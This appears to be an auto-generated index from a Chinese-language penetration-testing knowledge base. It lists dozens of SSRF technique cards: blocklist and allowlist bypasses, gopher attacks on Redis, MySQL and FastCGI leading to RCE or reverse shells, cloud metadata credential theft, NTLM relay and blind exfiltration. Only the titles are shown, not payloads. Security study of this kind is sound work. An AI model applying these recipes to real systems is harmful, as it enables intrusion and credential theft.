| [SSRF 域名黑名单绕过：把域名字母换成带圈/封闭式字母数字（ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ），客户端经 UTS46/IDNA 映射回 ASCII 域名](web-generic-ssrf-enclosed-alphanumeric-idna-host-blacklist-bypass.md) | verified | medium | 2026-12-18 |
| [SSRF 打 Redis：inline 协议、CRLF 注入与认证 pipeline](web-generic-ssrf-redis-inline-protocol-crlf.md) | verified | high | 2026-11-05 |
| [SSRF 打本机随机端口内部服务：遍历 127.0.0.1 端口段按响应差异定位第二实例，再借其文件下发接口读敏感文件](web-generic-ssrf-localhost-random-port-range-service-discovery.md) | verified | high | 2026-12-13 |
| [SSRF 支持 file:// 时先读 /etc/hosts：拿到容器主机名与内网网段再定向扫端口](web-generic-ssrf-file-hosts-internal-segment-recon.md) | verified | high | 2026-11-08 |
| [SSRF 校验与请求两次 DNS 解析：DNS 重绑定 + 短 TTL 竞争访问 127.0.0.1 内部服务](web-generic-ssrf-dns-rebinding-double-resolution-bypass.md) | verified | high | 2026-11-07 |
| [SSRF 白名单绕过：双重 URL 编码](web-generic-ssrf-fragment-double-urlencode-allowlist-bypass.md) | verified | high | 2026-11-11 |
| [SSRF 短写 IP 127.1 绕过黑名单 + 302 重定向把 POST 转成 GET 访问内网](web-generic-ssrf-short-form-ip-302-post-to-get.md) | verified | high | 2026-11-06 |
| [SSRF 经 301 重定向进入 gopher：localhost 端口扫描与任意 TCP 报文打 OMI](web-generic-ssrf-redirect-gopher-localhost-portscan-omi.md) | verified | high | 2026-11-05 |
| [SSRF 经 gopher 打 SMTP 25 代发邮件：302 Location 指向 gopher:// 并用 %0A 拼接 HELO/MAIL FROM/RCPT TO/DATA 指令](web-generic-ssrf-gopher-smtp-mail-relay-spam.md) | verified | medium | 2026-12-18 |
| [SSRF 经 gopher 构造原始 POST 打内网仅收 POST 的漏洞（命令执行/XXE/Tomcat PUT）](web-generic-ssrf-gopher-post-internal-post-endpoint.md) | verified | high | 2026-11-17 |
| [SSRF 经 gopher 重放 MySQL 空口令会话，写 UDF 插件提权并反弹 shell](web-generic-ssrf-gopher-mysql-replay-udf-rce.md) | verified | high | 2026-11-17 |
| [SSRF 绕过私有 IP 校验：InetAddress 只校验初始 host，攻击机 302 由 HttpURLConnection 自动跟随到 127.0.0.1，命中仅本机可访问的管理路由](web-generic-ssrf-private-ip-check-302-redirect-localhost-trust.md) | verified | high | 2026-12-10 |
| [SSRF 读取云元数据获取临时凭证](cloud-metadata.md) | draft | high | 2026-11-04 |
| [SSRF 重定向协议校验绕过：Location 仅检查包含 http://，file:///etc/passwd#http://... 以 file 协议读取本地文件](web-generic-ssrf-location-contains-http-file-scheme-fragment-file-read.md) | verified | high | 2026-12-14 |
| [SSRF 重定向链绕过与错误路径回显：Refresh/Meta Refresh/X-Next 七跳访问 127.0.0.1 内部接口](web-generic-ssrf-redirect-chain-meta-refresh-error-body.md) | verified | high | 2026-11-07 |
| [SSRF 黑名单屏蔽 127/::1/local 时用 0.0.0.0 访问本机：Linux 上连接 0.0.0.0 落到回环](web-generic-ssrf-zero-ipv4-loopback-blacklist-bypass.md) | verified | high | 2026-12-20 |
| [SSRF 黑名单绕过：用带圈数字（⑫→12、⑦→7、①→1）拼出“非规范 IP”主机，检查看到的只是 Unicode 字符，cURL 经 IDNA/UTS46 映射后才变成 12.0.0.1 / 127.0.0.1](web-generic-ssrf-enclosed-digit-idn-ip-host-blacklist-bypass.md) | verified | medium | 2026-12-20 |
| [SSRF/XXE 打本机 127.0.0.1:2000 的 XML 命令代理守护进程：proxy_request 的 command_name/operation_name/parameter(disk) 被拼进 /bin/sh -c 脚本，disk 里反引号命令注入 → root RCE（守护进程 strstr 找 <?xml 容忍请求前缀）](web-generic-ssrf-local-xml-command-proxy-daemon-param-backtick-root-rce.md) | verified | high | 2026-12-20 |
| [TaoCMS 3.0.2 后台采集 SSRF：front 参数任意 URL，titlepreg 传 (.*) 强制回显抓取内容，file:// 末尾 ?/# 截断拼接页码](web-generic-ssrf-taocms-spider-front-url-regex-output-file-read.md) | verified | high | 2026-11-14 |
| [TCPDF writeHTML 的 link href 触发 fileGetContents SSRF：302 跳 gopher 向内网 Flask 发送原始 HTTP 报文](web-generic-ssrf-tcpdf-link-href-filegetcontents-gopher.md) | verified | medium | 2026-11-09 |
| [ThinkPHP5 微盘 Api::post_curl 未过滤 url 的 SSRF：可控 URL 进入 curl_init/curl_exec 向内网发 POST（关闭证书校验）](web-generic-ssrf-thinkphp5-api-post-curl-unfiltered-url.md) | verified | medium | 2026-11-21 |
| [TLS1.2 会话复用 session_id 投毒 SSRF：DNS 重绑定或 AAAA 回退把攻击者字节送进本地服务](web-generic-ssrf-tls-session-id-poisoning-rebinding.md) | verified | high | 2026-11-18 |
| [TPshop 前台 qr_code 的 head_pic 参数 curl SSRF：仅要求 http 前缀（http/s），响应写入 upload/qr_code/<time><rand>.png 留存（Image::open 报错不删文件），配合 fileList 目录遍历枚举定位即得盲 SSRF 回显](web-generic-ssrf-tpshop-qr-code-head-pic-curl-response-file-echo.md) | verified | high | 2026-12-16 |
| [UEditor PHP 1.4.3.3 catchimage saveRemote 的 DNS 重绑定 SSRF：gethostbyname 校验外网 IP 后 get_headers/readfile 再次解析，第 2 跳指向可控外网 server 返 200 image、第 3 跳打内网并落盘回读](web-generic-ssrf-ueditor-php-1433-catchimage-dns-rebinding-triple-resolution.md) | verified | high | 2026-12-17 |
| [Unicode NFKC/IDNA 主机名拆分绕过 URL host 白名单：℆ 规范化后注入 /，file:// 经 urlopen 读取本地文件](web-generic-ssrf-unicode-nfkc-idna-host-split-whitelist-bypass.md) | verified | high | 2026-12-14 |
| [URL userinfo 混淆：用 user:pass@host 绕过前缀白名单 SSRF 与 WAF 关键词检测](web-generic-ssrf-url-userinfo-prefix-allowlist-bypass.md) | verified | high | 2026-11-05 |
| [URL 前缀白名单被 trusted.com.attacker.com 绕过：字符串前缀匹配不等于主机校验](web-generic-ssrf-hostname-subdomain-prefix-allowlist-bypass.md) | verified | high | 2026-11-07 |
| [URL 图片下载功能（pycurl）SSRF：file:// 读任意文件，/proc/mounts 定位 webroot 读 Django settings.py/views.py，下载内容以 uuid 落盘 media 成为可控文件](web-generic-ssrf-pycurl-url-download-file-proc-mounts-source-disclosure.md) | verified | high | 2026-12-19 |
| [URL 域名白名单只查子串/parse_url host 时，用 data:// 伪协议把允许域名放进 host 位投递任意内容（XXE/SSRF 载荷）](web-generic-ssrf-data-wrapper-host-position-domain-allowlist-bypass.md) | verified | high | 2026-12-14 |
| [URL 所有权校验（verify-url 抓 app.txt）回显非 200 响应正文且跟随 301：重定向进 AWS VPC 访问未授权 Elasticsearch 9200](web-generic-ssrf-url-verify-apptxt-echo-redirect-aws-vpc-elasticsearch.md) | verified | medium | 2026-12-18 |
| [URL 抓取回显型 SSRF 转同源 XSS：page 参数把远程资源原样渲染，恶意 SVG 脚本在目标域执行；未禁 file:// 时同参数读本地文件](web-generic-ssrf-url-fetch-render-remote-svg-xss-file-read.md) | verified | medium | 2026-12-18 |
| [URL 拉取式上传 + 断点续传 Range 下载器跟随 302：跳转响应体被当作文件分片持久化，下载产物即回显 SSRF](web-generic-ssrf-resumable-range-download-302-follow-stored-file-echo.md) | verified | medium | 2026-12-14 |
| [URL 解析器分歧导致主机白名单绕过 SSRF](web-generic-ssrf-url-parser-differential-allowlist-bypass.md) | verified | high | 2026-11-04 |
| [vLLM MediaConnector 多模态 image_url SSRF：urlparse 白名单与 aiohttp WHATWG 解析分歧（CVE-2026-24779）](web-generic-ssrf-vllm-media-connector-urlparse-aiohttp-differential.md) | verified | medium | 2026-11-06 |
| [Wallos testwebhooknotifications.php 未校验私有/保留 IP 的 SSRF（CVE-2026-30839）](web-generic-ssrf-wallos-testwebhook-notifications-private-ip.md) | verified | high | 2026-11-05 |
| [WeasyPrint HTML 转 PDF：link rel=attachment 的 file:// 读取本地文件并嵌入 PDF](web-generic-ssrf-weasyprint-attachment-file-read.md) | verified | high | 2026-11-12 |
| [wget 简写解析把「参数@主机:端口」当成 ftp://host/path，用十进制 IP 绕过点号黑名单把 URL 里的秘密外带到自建 FTP 日志](web-generic-ssrf-wget-shorthand-ftp-decimal-ip-secret-path-exfil.md) | verified | medium | 2026-11-09 |
| [Windows libcurl ≤7.67 的 file:// 后接 UNC 走私 SMB：SSRF 泄露 NTLMv2 哈希，爆破口令或 ntlmrelayx 中继拿 RCE（CVE-2019-15601）](web-generic-ssrf-curl-file-unc-smb-smuggling-ntlm-relay.md) | verified | high | 2026-11-13 |
| [Windows libcurl 下 pathinfo 后缀白名单绕过：file:///c:/windows/win.ini 追加 ?.jpg 或 #.jpg 读取本地任意文件](web-generic-ssrf-curl-pathinfo-extension-windows-fragment-query-bypass.md) | verified | high | 2026-11-13 |
| [wkhtmltopdf PDF 导出 HTML 注入：iframe 指向攻击者 302 重定向到 file://，渲染器把 /etc/passwd 与 ~/.ssh/id_rsa 读进 PDF](web-generic-ssrf-wkhtmltopdf-iframe-302-redirect-file-protocol-local-file-read.md) | verified | high | 2026-12-20 |
| [WordPress xmlrpc.php pingback.ping SSRF：私网地址被过滤时改打外部地址，借服务端抓取 sourceUri 完成请求](web-generic-ssrf-wordpress-xmlrpc-pingback-external-address.md) | verified | medium | 2026-12-14 |
| [XML-RPC 业务方法 URL 参数 SSRF：dvws.CheckUptime(url) 由服务端请求任意地址并回传结果](web-generic-ssrf-xmlrpc-method-url-param-server-fetch.md) | verified | high | 2026-11-12 |
| [万户OA rssproxy.jsp SSRF：rssUrl 直入 new URL().openConnection() 并回显](web-generic-ssrf-whir-ezoffice-rssproxy-urlconnection.md) | verified | high | 2026-11-07 |
| [主机覆盖：Host 头白名单只查 Host，请求行 absolute-form 的 http://内网主机/ 才是实际路由目标，绕过白名单访问内网站点](web-generic-ssrf-absolute-form-request-target-host-override-whitelist.md) | verified | medium | 2026-12-22 |
| [云 WAF 容忍 Host: 受管域:端口@攻击者域 的端口段并仍路由到受管域；受管域后端把 Host 原文拼成 URL 后按 userinfo 解析，以「受管域:端口」为凭据向攻击者域发 Basic 认证并暴露后端位置](web-generic-ssrf-host-header-userinfo-at-waf-routing.md) | verified | medium | 2026-12-22 |
| [仅 HTTP 的 SSRF 借 Python urllib CRLF 注入打内网 Redis：请求行注入内联命令 AUTH/CONFIG SET/SLAVEOF 写 shell](web-generic-ssrf-urllib-crlf-redis-slaveof-shell.md) | verified | medium | 2026-11-18 |
| [代理 Host 黑名单绕过：内网主机名被按字面拒绝，改用 <hex-ip>.ip.<domain> 编码 Host 指向内网 IP 访问内部服务](web-generic-ssrf-host-header-hex-ip-domain-internal-hostname-deny-bypass.md) | verified | medium | 2026-12-19 |
| [信呼OA 2.6.0 downwxpic picurl 解密后进 curl：file:// 读取本地文件并借上传目录条件竞争回读](web-generic-ssrf-xinhu-downwxpic-picurl-file-read-race.md) | verified | high | 2026-11-09 |
| [允许上传 .url 快捷方式 + share 解析 URL：file:// 协议读取服务器本地文件](web-generic-ssrf-url-shortcut-upload-file-scheme-read.md) | verified | high | 2026-11-06 |
| [公网暴露的内部 API Explorer 调试前端：硬编码全局身份令牌 + 内置跨域代理，可任意调用内部 API（SSRF 式）并按邮箱/姓名/电话查询用户资料](web-generic-ssrf-apiexplorer-hardcoded-token-proxy-ssrf.md) | verified | low | 2026-12-18 |
| [公链节点 RPC addnode 未校验目标地址：认证后令节点连接任意 host:port，按响应时间侧信道探测本机/内网开放端口](web-generic-ssrf-blockchain-node-rpc-addnode-port-probe.md) | verified | high | 2026-11-12 |
| [内部图片代理 URL 拼用户名 + ? 截断强制 .jpg 后缀：../ 穿越本地静态服务器读应用源码](web-generic-ssrf-internal-static-server-query-truncation-traversal.md) | verified | high | 2026-12-14 |
| [发票 JSON 的样式键拼进 HTML style 块：用 }</style//<img …> 绕过 </*> 过滤注入 link rel=attachment，借 WeasyPrint 把 file:///app/main.py 附入 PDF](web-generic-ssrf-weasyprint-invoice-json-style-breakout-attachment-file-read.md) | verified | medium | 2026-12-16 |
| [只校验 URL 前缀 ^https:// 的 SSRF：用攻击者控制的 HTTPS 临时域名回 302 到 gopher://127.0.0.1:9000，伪造 FastCGI 执行任意 PHP](web-generic-ssrf-https-prefix-check-302-gopher-fastcgi.md) | verified | medium | 2026-11-09 |
| [可控 Host 被拼进回源 URL 路径后再规范化：Host 填 ../?x=<泛解析回环域> 得到 http://outage.<回环域>/?x=...，借通配解析打到 127.0.0.1](web-generic-ssrf-host-value-path-normalization-wildcard-loopback-ssrf.md) | verified | medium | 2026-12-22 |
| [后台"网络提取"图片 SSRF：curl 未限制协议读 file:// 任意文件，抓取内容按 URL basename 落盘 uploads，后缀校验失败跳过 unlink 使文件永久留存（可植入 .php）](web-generic-ssrf-image-extract-curl-file-scheme-file-write-persist.md) | verified | high | 2026-12-11 |
| [后台模板缓存接口 curl_get 未限制协议：file:// 读取 config.php 与内网 SSRF](web-generic-ssrf-php-curl-get-file-scheme-config-read.md) | verified | high | 2026-11-05 |
| [后台配置推送地址直接 new URL().openConnection()：盲 SSRF 打内网与 DNSLog 验证](web-generic-ssrf-configurable-push-url-blind.md) | verified | high | 2026-11-05 |
| [后台预览面板 target_url 任意抓取：SSRF 访问 127.0.0.1 内部诊断路由回显 flag](web-generic-ssrf-preview-panel-target-url-localhost.md) | verified | high | 2026-11-06 |
| [商户联系接口 mechanic_api 参数全响应 SSRF：服务端抓取任意 URL 并把响应回显](web-generic-ssrf-merchant-contact-mechanic-url-fetch.md) | verified | high | 2026-11-15 |
| [图片代理接口的 url 参数未限制协议：file:// 读取服务器任意文件并列出目录](web-generic-ssrf-image-proxy-url-param-file-scheme-arbitrary-read.md) | verified | medium | 2026-11-08 |
| [图片后缀正则 + 可控 Cookie 主机校验被同域 redirect.php 参数与 # fragment 绕过：curl FOLLOWLOCATION 打内网 Struts2 REST（S2-037）RCE 并借 base64 img 回显](web-generic-ssrf-redirect-param-fragment-suffix-regex-loopback-struts2.md) | verified | medium | 2026-12-15 |
| [在线 HTML 转 PDF 转换器服务端渲染攻击者 HTML：svg onload 的 document.write(document.location) 泄露后端临时文件路径，iframe file:// 尝试读本地文件](web-generic-ssrf-html-to-pdf-online-converter-iframe-file-svg-onload.md) | verified | low | 2026-12-18 |
| [在线视频转换服务的 FFmpeg SSRF：上传内嵌 m3u8/HLS 播放列表的恶意 AVI，让转换器代请求任意 URL 并尝试读本地文件](web-generic-ssrf-ffmpeg-online-video-converter-avi-m3u8.md) | verified | low | 2026-12-18 |
| [多层 URL 抓取只校验外层：0.0.0.0 通过公网判定 + 内层 url 参数未过 WAF 的 SSRF 绕过](web-generic-ssrf-outer-url-waf-inner-url-bypass.md) | verified | high | 2026-11-17 |
| [多层解码错位：完整 URL 编码的 DWORD 绕过 WAF 访问云 metadata](web-generic-ssrf-multi-layer-decode-dword-waf-bypass.md) | verified | high | 2026-11-05 |
| [存储型 XSS 借管理员浏览器打同源 URL 抓取接口：XHR 调站内 request.php 的 url 参数 SSRF，file:// 读文件并用 gopher 打内网 Redis](web-generic-ssrf-stored-xss-admin-xhr-same-origin-url-fetch-gopher-redis.md) | verified | medium | 2026-12-18 |
| [工作流 HTTP 节点 SSRF：节点 URL 完全由用户配置，HttpRequestNode.onProcess 交给 HttpClient 执行并把 status_code/responseBody 回显到节点输出，可读内网与 loopback（GHSA-f242-p6hx-jxv5）](web-generic-ssrf-workflow-http-node-url-apache-httpclient-response-echo.md) | verified | high | 2026-12-25 |
| [开放重定向表象实为服务端 SSRF：ASP.NET MVC 路径路由把路径里的 http(s) URL 当上游目标交给 proxy_pass，RequestBin 双 IP X-Forwarded-For 证实服务端请求 → 端口扫描 / AWS EC2 元数据 identity-credentials 凭证](web-generic-ssrf-open-redirect-path-route-proxy-imds-identity-credentials.md) | verified | high | 2026-12-15 |
| [微服务内部调用 URL 的路径变量注入：%2f../ 穿越 + %3F/%23 改写内部查询参数，无鉴权内部接口回显任意用户访问令牌](web-generic-ssrf-microservice-path-variable-traversal-query-injection-token-leak.md) | verified | high | 2026-12-16 |
| [恶意 FTP 服务器 PASV 重定向驱动服务端 FTP 客户端 SSRF——RETR 下发载荷后用 STOR 把 HTTP 请求送进 127.0.0.1 仅本地接口](web-generic-ssrf-ftp-client-pasv-redirect-localhost-shell.md) | verified | medium | 2026-11-16 |
| [恶意 FTP 服务器拒绝 EPSV/PASV 迫使 Java FtpClient 回退主动模式：EPRT 把客户端内网 IP 与本地数据端口泄露给服务器](web-generic-ssrf-java-ftp-client-pasv-reject-active-eprt-internal-ip-leak.md) | verified | medium | 2026-12-22 |
| [意见反馈图片 URL 由服务端抓取：盲 SSRF 外带回连与内网探测](web-generic-ssrf-feedback-image-url-fetch.md) | verified | medium | 2026-11-07 |
| [数据集包远程数据源 URL SSRF：平台服务端按 XML 声明抓取 http/ftp 并把失败异常回显，泄漏内网服务 Banner](web-generic-ssrf-dataset-remote-file-url-error-banner.md) | verified | high | 2026-12-21 |
| [无回显 JS 注入/盲 SSRF 的响应外带：fetch 第一跳后 .then(res=>res.text()).then(r=>fetch(attacker+'?r='+r)) 二次请求回传响应体，读 EC2 IMDS 临时凭证](web-generic-ssrf-js-fetch-promise-chain-blind-response-exfil.md) | verified | high | 2026-12-20 |
| [无回显 SSRF 协议面枚举：VPS nc 监听 dict/sftp/ldap/tftp/gopher 回连 banner，判定支持的 scheme 与出网能力](web-generic-ssrf-blind-scheme-probe-oob-nc-banner.md) | verified | high | 2026-12-14 |
| [服务端 curl 执行用户 URL：gopher 构造原始 HTTP 请求绕过仅 localhost 管理校验](web-generic-ssrf-curl-gopher-loopback-admin.md) | verified | high | 2026-11-05 |
| [极致CMS(JIZHICMS) 2.5.4 后台插件配置 webapi 直接拼接进 curl_exec：# 截断强制 ?version= 后缀请求内网](web-generic-ssrf-jizhicms-plugins-webapi-curl-admin.md) | verified | high | 2026-12-12 |
| [灵当 CRM 微信营销文章采集盲 SSRF：module=Articles&action=copyLinkToContent 把 url 传入 WxCrawler::file_get_contents，匹配失败即 exit 只能带外验证](web-generic-ssrf-lingdang-crm-marketing-wxcrawler-file-get-contents.md) | verified | high | 2026-12-10 |
| [盲 SSRF 升级 RCE：logo/标题抓取接口经 302 跳转 gopher 打 localhost Redis，时间差端口扫描 + Gopherus 反弹 shell](web-generic-ssrf-blind-logo-grabber-302-gopher-redis-reverse-shell.md) | verified | high | 2026-11-17 |
| [盲 SSRF 回连 VPS 泄露源站真实 IP 绕过 CDN，反查同 IP 旁站并用域名弱口令进后台 getshell](web-generic-ssrf-callback-origin-ip-reverse-sibling-webshell.md) | verified | medium | 2026-11-17 |
| [盲 SSRF 的 canary 端点库：用内网应用自带的 URL 抓取/XML 解析端点把命中转成出站回连](web-generic-ssrf-internal-service-canary-endpoint-catalog.md) | verified | high | 2026-11-18 |
| [盲 SSRF 经 gopher 打内网 Selenium Grid（JsonWireProtocol）：POST /wd/hub/session 建会话 → POST /session/{id}/url 导航 file:/// → GET /session/{id}/screenshot 取 JSON 内 base64 截图读文件](web-generic-ssrf-selenium-grid-gopher-jsonwire-session-screenshot-file-read.md) | verified | high | 2026-12-19 |
| [盲 SSRF 验证方法论：用 canary 回连证明内网命中，结合状态码/长度/时间侧信道与 DNS 数据扩展内网主机](web-generic-ssrf-blind-canary-sidechannel-internal-host-discovery.md) | verified | high | 2026-11-18 |
| [硬编码 CDN 主机的文件下载接口 SSRF：file 参数追加 @域名 改写取数主机，HTTPS 302 跳转读 AWS 元数据](web-generic-ssrf-hardcoded-host-download-at-userinfo-metadata.md) | verified | medium | 2026-12-14 |
| [禅道 AI 模型测试连接 base 参数无校验：服务端 curl 任意 URL 探测内网端口](web-generic-ssrf-zentao-ai-model-test-connection.md) | verified | high | 2026-11-05 |
| [禅道后台 Webhook 支持 file:// 协议导致服务端任意文件读取](web-generic-ssrf-zentao-webhook-file-protocol-arbitrary-read.md) | verified | high | 2026-11-05 |
| [等价 IP 表示绕过 SSRF 字符串黑名单](web-generic-ssrf-ip-notation-blacklist-bypass.md) | verified | high | 2026-11-04 |
| [缓存/预取代理把绝对 URL 资源当缓存填充：后端 XSS 写 <img src="http://内网主机/路径/fake.jpg"> 让前端代理抓取并缓存内网响应，再把 XSS 升级为可读取的 SSRF](web-generic-ssrf-cache-prefetch-absolute-img-url-xss-to-ssrf.md) | verified | medium | 2026-12-22 |
| [自建权威 DNS 解码编码子域返回内网 IP：IPv4 写成 hex（点分串十六进制）/int（十进制整数）/字母映射放进子域标签，SSRF 目标主机名不含内网地址字面量，可批量生成子域做内网地址 fuzz](web-generic-ssrf-authoritative-dns-encoded-subdomain-internal-ip-fuzz.md) | verified | medium | 2026-12-22 |
| [贝云CMS 前台 application/index/controller/User.php 的 Post($curlPost,$url) 用户可控 url 直接 curl_exec：file:// 读任意文件与内网探测 SSRF](web-generic-ssrf-beiyun-cms-user-post-curl-file-scheme.md) | verified | medium | 2026-12-15 |
| [路径段 base64 编码 URL 参数的 SSRF：/auth/getimage/aHR0cDovLw== 解码即内网 URL，服务端解码后直接发起请求取内网 flag](web-generic-ssrf-base64-url-path-segment-getimage.md) | verified | medium | 2026-12-22 |
| [远程头像 URL 抓取未校验内网地址，SSRF 读取仅内网暴露的服务](web-generic-ssrf-avatar-urlopen-internal-service.md) | verified | high | 2026-11-05 |
| [远程文件上传接口 fileUrl 支持 file:// 实现 SSRF 任意文件读取](upload-api-fileurl-ssrf-file-read.md) | verified | high | 2026-12-22 |
| [连接器测试接口 SSRF：IMAP 测试与网站抓取参数直连任意主机](web-generic-ssrf-connector-imap-website-test-endpoints.md) | verified | high | 2026-11-05 |
| [通用代理 API 接收 url/method/body/headers 全可控：SSRF 打仅监听 127.0.0.1 的内部 /v1/api/flag 路由执行 /readflag 取回 flag](web-generic-ssrf-proxy-api-json-arbitrary-url-localhost-readflag.md) | verified | high | 2026-12-13 |
| [错误 Host 路由到内网行文本管理端口：GET 带 Content-Length 请求体把一行管理命令喂给 ATS Overseer 类管理口，get/set 改配置开 SOCKS 代理](web-generic-ssrf-host-routing-line-protocol-admin-content-length-command-injection.md) | verified | medium | 2026-12-22 |
| [静态 DNS 解析 nip.io 绕过仅前缀/包含式域名白名单：<可信前缀>.<IP>.nip.io 通过校验却解析到任意（内网）IP](web-generic-ssrf-nip-io-static-dns-prefix-allowlist-bypass.md) | verified | medium | 2026-11-08 |
<!-- AUTO-INDEX:END -->

## 新增规范

- 一张卡只描述一个场景/技巧，文件名使用英文 kebab-case。
- frontmatter 必填字段见 `PLAN.md` 第 6 节。
- 新增前必须运行 `python tools/kb.py dedup --draft <file>`。
- 写完后运行 `python tools/kb.py validate`。
